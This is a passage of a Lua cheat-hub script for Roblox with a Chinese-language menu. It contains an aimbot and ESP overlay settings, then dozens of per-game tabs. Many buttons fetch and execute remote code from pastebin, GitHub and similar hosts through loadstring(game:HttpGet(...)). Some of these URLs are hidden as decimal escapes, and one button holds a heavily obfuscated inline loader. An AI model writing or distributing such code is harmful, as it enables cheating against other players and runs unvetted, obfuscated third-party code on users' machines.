                if playerNameTexts[name] then playerNameTexts[name].Visible = false end
            end
        end
    end

    -- 连接线（从屏幕中心到当前瞄准部位）
    if ShowConnLine then
        if not connections.line then
            connections.line = Drawing.new("Line")
        end
        local line = connections.line
        if AimEnabled and best and best.part then
            local predictedScreenPos, onScreen = CurrentCamera:WorldToViewportPoint(best.predicted)
            if onScreen then
                line.Visible = true
                line.From = screenCenter
                line.To = Vector2.new(predictedScreenPos.X, predictedScreenPos.Y)
                line.Color = Color3.fromRGB(255, 0, 0)
                line.Thickness = 2
                line.Transparency = 1
            else
                line.Visible = false
            end
        else
            line.Visible = false
        end
    else
        if connections.line then connections.line.Visible = false end
    end
end)

-- ===================== UI 设置 =====================
Tab_A:Toggle({Title = "启用自瞄", Default = false, Color = Color3.fromRGB(255,0,0), Callback = function(v) AimEnabled = v end})
Tab_A:Slider({Title = "自瞄范围", Step = 1, Value = {Min=20, Default=100, Max=300}, Callback = function(v) local r = type(v)=="table" and v[1] or v; AimRadius = math.floor(r); FovCircle.Radius = AimRadius end})
Tab_A:Slider({Title = "平滑度", Step = 0.01, Value = {Min=0.01, Default=0.5, Max=1}, Decimals = 2, Callback = function(v) local s = type(v)=="table" and v[1] or v; AimSmoothness = math.clamp(s,0.01,1) end})
Tab_A:Slider({Title = "自瞄预判", Step = 0.01, Value = {Min=0, Default=0.05, Max=0.3}, Decimals = 2, Callback = function(v) local p = type(v)=="table" and v[1] or v; AimPrediction = math.clamp(p,0,0.3) end})
Tab_A:Slider({Title = "自瞄距离", Step = 10, Value = {Min=10, Default=300, Max=1000}, Callback = function(v) local d = type(v)=="table" and v[1] or v; MaxDistance = math.clamp(d,10,1000) end})
Tab_A:Dropdown({Title = "瞄准部位", Values = BodyPartsList, Default = 1, Callback = function(selected, idx)
    if type(selected)=="string" then AimPart = selected
    elseif type(idx)=="number" and BodyPartsList[idx] then AimPart = BodyPartsList[idx]
    elseif type(selected)=="number" and BodyPartsList[selected] then AimPart = BodyPartsList[selected]
    else AimPart = BodyPartsList[1] end
end})
Tab_A:Dropdown({Title = "优先目标", Values = {"离准心最近","离自身最近","最低血量"}, Default = 1, Callback = function(selected, idx)
    local map = {["离准心最近"]="ClosestToCrosshair",["离自身最近"]="ClosestToPlayer",["最低血量"]="LowestHealth"}
    if type(selected)=="string" then PriorityMode = map[selected] or "ClosestToCrosshair"
    elseif type(idx)=="number" then local v = {"离准心最近","离自身最近","最低血量"}; PriorityMode = map[v[idx]] or "ClosestToCrosshair" end
end})
Tab_A:Toggle({Title = "隐藏FOV圈", Default = false, Color = Color3.fromRGB(255,255,255), Callback = function(v) HideFovCircle = v end})
Tab_A:Toggle({Title = "队伍检测", Default = false, Color = Color3.fromRGB(0,255,0), Callback = function(v) TeamCheck = v end})
Tab_A:Toggle({Title = "检测墙壁", Default = true, Color = Color3.fromRGB(255,255,0), Callback = function(v) WallCheck = v end})
Tab_A:Toggle({Title = "灯泡透视", Default = false, Color = Color3.fromRGB(200,50,255), Callback = function(v)
    BulbESP = v
    if BulbESP then
        for _,pl in ipairs(Players:GetPlayers()) do if pl~=LocalPlayer and pl.Character then spawn(function() addHeadESP(pl.Character) end) end end
    else
        for _,pl in ipairs(Players:GetPlayers()) do if pl~=LocalPlayer and pl.Character then spawn(function() removeHeadESP(pl.Character) end) end end
    end
end})

-- 新增六个多选开关
Tab_A:Toggle({Title = "边框", Default = false, Color = Color3.fromRGB(0,255,0), Callback = function(v)
    ShowOutline = v
    syncOutlineState()
end})
Tab_A:Toggle({Title = "射线", Default = false, Color = Color3.fromRGB(0,255,255), Callback = function(v) ShowBeam = v end})
Tab_A:Toggle({Title = "显示距离", Default = false, Color = Color3.fromRGB(255,165,0), Callback = function(v) ShowDistance = v end})
Tab_A:Toggle({Title = "显示血量", Default = false, Color = Color3.fromRGB(255,50,50), Callback = function(v) ShowHealth = v end})
Tab_A:Toggle({Title = "显示名称", Default = false, Color = Color3.fromRGB(255,255,0), Callback = function(v) ShowName = v end})
Tab_A:Toggle({Title = "连接线", Default = false, Color = Color3.fromRGB(255,0,0), Callback = function(v) ShowConnLine = v end})

local Tab_B = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "子追",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_hub = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "其他脚本",
    ["Icon"] = "rbxassetid://87107069659024",
})

Tab_hub:Button({
    ["Title"] = "走马观花",
    ["Callback"] = function()
        loadstring(game:HttpGet"https://pastebin.com/raw/XPTiVKWx")()
        end
})

Tab_hub:Button({
    ["Title"] = "叶脚本",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/roblox-ye/QQ515966991/refs/heads/main/ROBLOX-CNVIP-XIAOYE.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "Rb",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/Yungengxin/roblox/refs/heads/main/Rb-Hub"))()
        end
})

Tab_hub:Button({
    ["Title"] = "老外定制",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastebin.com/raw/Piw5bqGq"))()
        end
})

Tab_hub:Button({
    ["Title"] = "沙脚本",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/114514lzkill/ShaHUB/refs/heads/main/ShaHUB"))()
        end
})

Tab_hub:Button({
    ["Title"] = "WU脚本",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/WUSCRIPT/WU-Script/d32b223a23ad84ef7c295656bff860e134eb8a90/77-obfuscated.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "密码 皮空脚本牛逼",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/smalldesikon/vv/1647f5471c89de3fba6b2f7d783173a4d51a2f54/%E5%8D%A1%E5%AF%86%E7%B3%BB%E7%BB%9F.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "BS",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.gitcode.com/Xingtaiduan/Scripts/raw/main/Loader.lua"))()
        end
--join QQ group:1057545155
--原本群聊因为管理员而遭封禁
})

Tab_hub:Button({
    ["Title"] = "XK",
    ["Callback"] = function()
        loadstring(game:HttpGet(('https://github.com/devslopo/DVES/raw/main/XK%20Hub')))()
        end
})

Tab_hub:Button({
    ["Title"] = "小皮",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/main/QQ1002100032-Roblox-Pi-script.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "XA",
    ["Callback"] = function()
        --[[NEW XA Hub / join QQ group:1057545155]]loadstring(game:HttpGet("https://raw.gitcode.com/Xingtaiduan/Scripts/raw/main/Loader.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "司马",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/whenheer/gfop/refs/heads/main/Protected_4687541665942703.lua"))()
        end
})

Tab_hub:Button({
    ["Title"] = "夜脚本",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/ylt410/roblox-Script/refs/heads/main/yejiaoben"))()
        end
})

Tab_hub:Button({
    ["Title"] = "殺脚本",
    ["Callback"] = function()
        --殺脚本通用脚本
loadstring(game:HttpGet("https://raw.githubusercontent.com/FengYu-X/_Hub_/refs/heads/X/sha.lua"))()
end
})

Tab_hub:Button({
    ["Title"] = "TXV3",
    ["Callback"] = function()
        TX = "TX Script"
loadstring(Game:HttpGet("https://raw.githubusercontent.com/JsYb666/TX-Free/refs/heads/main/TX-V3.0"))()
end
})

Tab_hub:Button({
    ["Title"] = "TXV2",
    ["Callback"] = function()
        Script = "Free永久免费"
loadstring(game:HttpGet("https://raw.githubusercontent.com/JsYb666/TX-Free-YYDS/refs/heads/main/FREE-TX-TEAM"))()
end
})

local Tab_Rtuvk = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "设置",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_Q = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "1GB!",
    ["Icon"] = "rbxassetid://87107069659024",
})

Tab_Q:Button({
    ["Title"] = "清风GB",
    ["Callback"] = function()
        local g,J do local b,H,W,k,C,d,h,y,i,Z:str=math.floor,math.random,table.remove,string.char,0,2,{},{},0,{}for b=1,256,1 do(Z)[b]=b end repeat local b:str=H(1,#Z)local g=W(Z,b);(y)[g]=k(g-1)until#Z==0 local P={}local function m()if#P==0 then C=(C*249+17923585491777)%35184372088832 repeat d=(d*250)%257 until d~=1 local g=d%32 local J=(b(C/2^(13-(d-g)/32))%4294967296.0)/2^g local H=b((J%1)*4294967296.0)+b(J)local W=H%65536 local k=(H-W)/65536 local h=W%256 local y=(W-h)/256 local i=k%256 local Z=(k-i)/256 P={h;y;i,Z}end return table.remove(P)end local j={}J=setmetatable({},{__index=j;__metatable=false})function g(b,J)local H=j if(H)[J]then else P={}local g=y C=J%35184372088832 d=J%255+2 local W=string.len(b);(H)[J]=``local k=9 for W=1,W,1 do k=((string.byte(b,W)+m())+k)%256;(H)[J]=(H)[J]..(g)[k+1]end end return J end end;((getgenv()))[(J)[g(`\212\150\016\250R\228'\022\194u`,10340260030745)]]=(J)[g(`\029\031\246.\030\203\027`,13178056209738)]local b={((getgenv()))[(J)[g(`\005\005\016\227K\252!\243AZ`,19750008173149)]];game};((function()return(b)[1](((b)[2])[(J)[g(`\127\208N\028\172\247\255`,17540952052054)]]((b)[2],(J)[g(`m}\164\030Z>\027\189\176\192}\239\173\172M\n\251\228\179\168[#X\006.\232\180|\209\092\209\138x oR @\146\1838\175\031\211^\020\142\223'z\209IW7\215R\212\229\167[\018\003\148\132\197\006\123\026\173\133\182\179\255\143\133J$\1836\134\207tx\2155n\197\176\194\171\130\239\192!g\b\021\001\253x\021\242\152\195\015\n\150F\190\019\0066\181\092\025\161:\172X\252`,35015068350116)]))end)())()
        end
})

Tab_Q:Button({
    ["Title"] = "STAR GB",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/Twbtx/tiamxiabuwu/main/STAR%20GB%20V%201-obfuscated.lua"))()
        end
})

Tab_Q:Button({
    ["Title"] = "我柳叶姐做的GB",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/wzhxll/Willow-leaf-making/refs/heads/main/README.md"))()
        end
})

Tab_Q:Button({
    ["Title"] = "WTB GB",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/S-WTB/Z/refs/heads/main/GB"))()
        end
})

Tab_Q:Button({
    ["Title"] = "改名",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://github.com/Akishiro1145/GBLOL/releases/download/GB%E6%94%B9%E5%90%8D/default.GB"))()
        end
})

Tab_Q:Button({
    ["Title"] = "zero GB",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://github.com/Akishiro1145/GBLOL/releases/download/GB%E6%94%B9%E5%90%8D/default.GB"))()
        end
})

Tab_Q:Button({
    ["Title"] = "飞行绕过",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/krlpl/Skinqs/refs/heads/main/%E9%A3%9E%E8%A1%8C.txt"))()
        end
})

Tab_Q:Button({
    ["Title"] = "鲨鱼GB",
    ["Callback"] = function()
        loadstring(game:HttpGet("\104\116\116\112\115\58\47\47\112\97\115\116\101\102\121\46\97\112\112\47\65\51\78\113\122\52\78\112\47\114\97\119"))()
        end
})

Tab_Q:Button({
    ["Title"] = "GB飞行V2",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/wzhxll/Skin-GB-YouDao-ez-9178-13-911-2011-02-06-FallingLeaves-Cuticle-Karisob-Ccat-Skin-666/refs/heads/main/README.md"))()
        end
})

Tab_Q:Button({
    ["Title"] = "GB动作",
    ["Callback"] = function()
        loadstring(game:HttpGet("\104\116\116\112\115\58\47\47\112\97\115\116\101\102\121\46\97\112\112\47\65\51\78\113\122\52\78\112\47\114\97\119"))()
        end
})

Tab_Q:Button({
    ["Title"] = "Acrane GB请开翻译",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/Cannifin/AiHub/refs/heads/main/.idiotreyhub"))()
    end
})

Tab_Q:Button({
    ["Title"] = "GB Hub请开翻译器",
    ["Callback"] = function()
    loadstring(game:HttpGet("\104\116\116\112\115\58\47\47\114\97\119\46\103\105\116\104\117\98\117\115\101\114\99\111\110\116\101\110\116\46\99\111\109\47\71\48\98\98\121\68\48\108\108\97\110\47\69\122\45\104\117\98\47\109\97\105\110\47\71\48\98\98\121\72\117\98"))()
    end
})

Tab_Q:Button({
    ["Title"] = "GB 加速 请开翻译器",
    ["Callback"] = function()
    (load or loadstring)(game:HttpGet("https://spaceb.in/LtaOpZqX/raw"))()
    end
})

Tab_Q:Button({
    ["Title"] = "GB 功能强 要卡",
    ["Callback"] = function()
    -- Script by Yuki
-- Join discord for updates: https://discord.gg/NyJqveBSY
loadstring(game:HttpGet("https://rawscripts.net/raw/Guts-and-Blackpowder-Katchi-Hub-90432"))()
    end
})

local Tab_W = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "2死铁轨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_E = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "3墨水游戏",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_R = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "4doors",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_T = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "5最强战场",
    ["Icon"] = "rbxassetid://87107069659024",
})

Tab_T:Button({
    ["Title"] = "索尼克",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/Reapvitalized/TSB/refs/heads/main/SIONELTNAMATLASIA.lua"))()
        end
})

Tab_T:Button({
    ["Title"] = "TSB(汉化)",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/ke9460394-dot/ugik/refs/heads/main/phantasm.lua"))()
    end
})

Tab_T:Button({
    ["Title"] = "五条悟",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/Kamyk-player/FinalSuperSenior/refs/heads/main/SaitamaToSuperSeniorGojo"))()
    end
})

Tab_T:Button({
    ["Title"] = "寒",
    ["Callback"] = function()
    getgenv().SCRIPT_KEY="ec1ecb11-0158-4854-b588-03f5c4c2ab7b";
loadstring(game:HttpGet("https://api.jnkie.com/api/v1/luascripts/public/79db7e6036c154e1fddb5da8924290c2da08b1d8865749fbc2c0cd92db72ced4/download"))()
    end
})

Tab_T:Button({
    ["Title"] = "xy(汉化)",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/shaozi886/xy/refs/heads/main/xy"))()
    end
})

Tab_T:Button({
    ["Title"] = "随处",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/ATrainz/Phantasm/refs/heads/main/Games/TSB.lua"))()
    end
})

Tab_T:Button({
    ["Title"] = "无限侧闪",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/10tempest01/tempest-hub/refs/heads/main/Launcher.lua"))()
    end
})

Tab_T:Button({
    ["Title"] = "卡密：SHJKHYJ",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/MIAN57/-/refs/heads/main/%E5%8D%A1%E5%AF%86%E6%BA%90%E7%A0%81.lua"))()
    end
})

Tab_T:Button({
    ["Title"] = "虚空秒杀",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://pastefy.app/REPoaFWC/raw",true))()
    end
})

Tab_T:Button({
    ["Title"] = "卡密：RoscriptsOnTop",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/RealOfficialSkully/Smm/main/Smm"))()
    end
})

Tab_T:Button({
    ["Title"] = "饿狼脚本",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://pastefy.app/afHQ7oyj/raw"))()
    end
})

Tab_T:Button({
    ["Title"] = "标准脚本",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://nicuse.xyz/MainHub.lua"))()
    end
})

Tab_T:Button({
    ["Title"] = "连续丢垃圾桶脚本",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/gycgchgyfytdttr/shenqin/refs/heads/main/V1.0.0.txt"))()
    end
})

Tab_T:Button({
    ["Title"] = "隐身V5",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://rawscripts.net/raw/The-Strongest-Battlegrounds-NSExpression-v2-a3-TSBG-20252"))()
    end
})

local Tab_Y = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "6植物大战脑红",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_U = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "7偷走脑红",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_I = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "8柔术",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_O = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "9终极战场",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_P = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "10蜜蜂模拟器",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_Z = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "11伐木大亨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_X = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "12元素大亨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_N = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "13餐厅大亨3",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_V = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "14餐厅大亨2",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_M = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "15Z波僵尸",
    ["Icon"] = "rbxassetid://87107069659024",
})

Tab_M:Button({
    ["Title"] = "专业版 请开翻译",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://pastebin.com/raw/1FpLjin2"))()
    end
})

local Tab_zxc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "16联盟大亨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ywt = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "17老奶奶大亨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_asd = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "18畸形动物园",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qwe = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "19盲射",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_poi = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "20薯片对战",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_lkj = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "21自然灾害",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_mnb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "22不要按下按钮",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qaz = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "23史诗小游戏",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_wsx = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "24无尽旅馆",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_edc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "25捐送模拟器",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_rfv = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "26越狱",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_tgb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "27监狱人生",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_yhn = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "28沙龙派对",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ujm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "29建造一架飞机",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ikm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "30逃离监狱",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_plm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "31海贼王",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ll = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "32逃离海啸",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_lll = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "33造船寻宝",
    ["Icon"] = "rbxassetid://87107069659024",
})

Tab_lll:Button({
    ["Title"] = "全球公认最强",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://luau.pro/storage/SkyboxMaker.lua"))()
    end
})

Tab_lll:Button({
    ["Title"] = "公认最标准",
    ["Callback"] = function()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/XRoLLu/UWU/main/BUILD%20A%20BOAT%20FOR%20TREASURE.lua'))()
    end
})

local Tab_llll = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "34 3008",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_lllll = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "35逃离老奶奶",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_llllll = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "36微笑性感染",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ii = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "37种植花园",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_iii = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "38 99夜",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_iiii = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "39被遗弃",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_iiiii = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "40活到7天",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_aa = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "41scp",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_aaa = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "42战斗大亨",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_aaaa = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "43决斗场",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_aaaaa = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "44吃世界",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_bb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "45撕咬之夜",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_bbb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "46在超市生活一周",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_bbbb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "47俄亥俄州",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_bbbbb = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "48力量传奇",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_rr = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "49速度传奇",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_rrr = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "50光剑传奇",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_rrrr = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "51FNF",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_rrrrr = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "52FNAF",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qq = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "53每秒增加速度",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qqq = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "54每秒增加跳跃",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qqqq = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "55巴掌模拟器",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_qqqqq = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "56模仿者",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zz = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "57伪装者",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zzz = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "56鲨口求生",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zzzz = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "57恐鬼症",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zzzzz = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "58后室",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_mm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "59战斗战士",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_mmm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "59犯罪",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_mmmm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "60一次长途旅行",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_mmmmm = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "61一路向西",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_nn = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "62压力",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_nnn = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "63格蕾丝",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_nnnn = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "64锻造",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_nnnnn = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "65暴力区",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_kk = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "66亡命速递",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_kkk = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "67 躲避67",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_kkkk = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "68传奇战斗",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_kkkkk = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "69挖穿后院",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_tt = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "70黑暗欺骗",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ttt = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "71兵工厂",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_tttt = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "72紧急汉堡",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ttttt = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "73地板是熔浆",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ss = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "74致命地板",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_sss = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "75收养我吧",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ssss = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "76锻造",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_sssss = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "77水手部件",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_cc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "78竞技对手",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ccc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "79钓到吧",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_cccc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "80钓鱼",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_ccccc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "81破坏者谜团2",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_jj = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "82踢出幸运方块",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_jjj = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "83索尔的随机生成",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_jjjj = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "84打扮惊动人",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_jjjjj = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "85泰坦巨人",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_doors = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "86成为幸运方块",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_doos = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "87丹迪的时间",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zqzc = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "88躲避",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_zrzh = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "89在末日灾变中生存下来",
